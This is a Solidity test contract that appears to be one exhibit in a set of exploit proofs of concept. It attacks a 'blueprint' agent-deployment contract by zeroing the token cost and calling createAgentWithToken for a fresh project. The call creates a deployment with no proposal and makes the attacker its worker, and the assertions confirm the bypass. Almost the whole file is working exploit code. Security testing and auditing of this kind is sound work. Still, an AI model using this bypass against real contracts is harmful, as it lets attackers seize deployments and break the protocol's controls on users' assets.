// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_128_L10b1_r2 is ExhibitHarness {
    function exploit() internal override {
        address attacker = vm.addr(0xA11CE);
        _attacker(attacker);
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);

        bytes32 freshProjectId = keccak256("fresh-project-l02");

        bytes memory attackData = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            freshProjectId, "dummy", attacker, "http://example.com", address(mockToken)
        );
        bool ok = _bypass("deploymentWithoutProposal", address(blueprint), attackData);
        assertTrue(ok, "bypass failed: deployment without proposal should succeed");

        (address solver, bytes32 proposalId, bytes32[] memory deploymentIds) =
            blueprint.getProjectInfo(freshProjectId);
        assertEq(proposalId, bytes32(0), "proposal should be zero");
        assertEq(deploymentIds.length, 1, "deployment should exist");
        assertEq(solver, address(0), "solver should be dummy");

        (, address deployWorkerAddr) = blueprint.requestDeploymentStatus(deploymentIds[0]);
        assertEq(deployWorkerAddr, attacker, "worker should be attacker");

        _impact("broken_invariant", 1);
    }
}
